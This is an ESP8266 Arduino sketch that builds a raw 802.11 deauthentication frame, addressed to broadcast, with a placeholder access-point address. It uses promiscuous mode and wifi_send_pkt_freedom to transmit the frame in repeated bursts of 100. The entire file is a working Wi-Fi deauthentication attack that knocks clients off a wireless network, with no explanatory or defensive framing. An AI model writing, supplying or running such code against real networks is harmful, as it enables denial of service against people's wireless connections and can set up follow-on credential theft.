#include <ESP8266WiFi.h>
extern "C" {
  #include "user_interface.h"
}
uint8_t deauthPacket[26] = {
  0xC0, 0x00, 0x3A, 0x01,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF,
  0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF,
  0x00, 0x00, 0x07, 0x00
};
void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_STA);
  wifi_promiscuous_enable(1);
  Serial.println("Sending Deauth...");
}
void loop() {
  for(int i=0; i<100; i++){
    wifi_send_pkt_freedom(deauthPacket, 26, 0);
    delay(1);
  }
  delay(2000);
}
